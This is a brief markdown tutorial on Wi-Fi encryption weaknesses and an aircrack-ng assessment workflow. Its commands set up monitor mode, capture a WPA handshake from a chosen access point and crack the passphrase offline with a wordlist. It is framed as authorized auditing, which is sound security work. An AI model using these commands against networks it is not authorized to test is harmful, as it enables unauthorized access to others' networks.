# Wi-Fi Security & Aircrack-ng Basics

> [!IMPORTANT]
> Only audit wireless networks you own or have explicit written permission to test.

## Wireless Encryption Standards
- **WEP**: Broken (RC4 key reuse) — never use.
- **WPA / WPA2-PSK**: Uses 4-way handshake; vulnerable to offline dictionary attacks if the passphrase is weak, and KRACK (unpatched clients).
- **WPA2/WPA3-Enterprise (802.1X)**: Uses RADIUS server + per-user credentials/certificates (recommended for organizations).
- **WPA3-Personal (SAE)**: Protects against offline dictionary attacks and provides forward secrecy.

## Authorized Assessment Workflow (`aircrack-ng` suite)
```bash
# 1. Enable monitor mode on wireless interface
sudo airmon-ng start wlan0

# 2. Capture nearby APs & clients
sudo airodump-ng wlan0mon

# 3. Capture 4-way handshake on target channel/BSSID
sudo airodump-ng -c 6 --bssid <AP_MAC> -w capture wlan0mon

# 4. Offline wordlist audit on captured handshake
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap
```
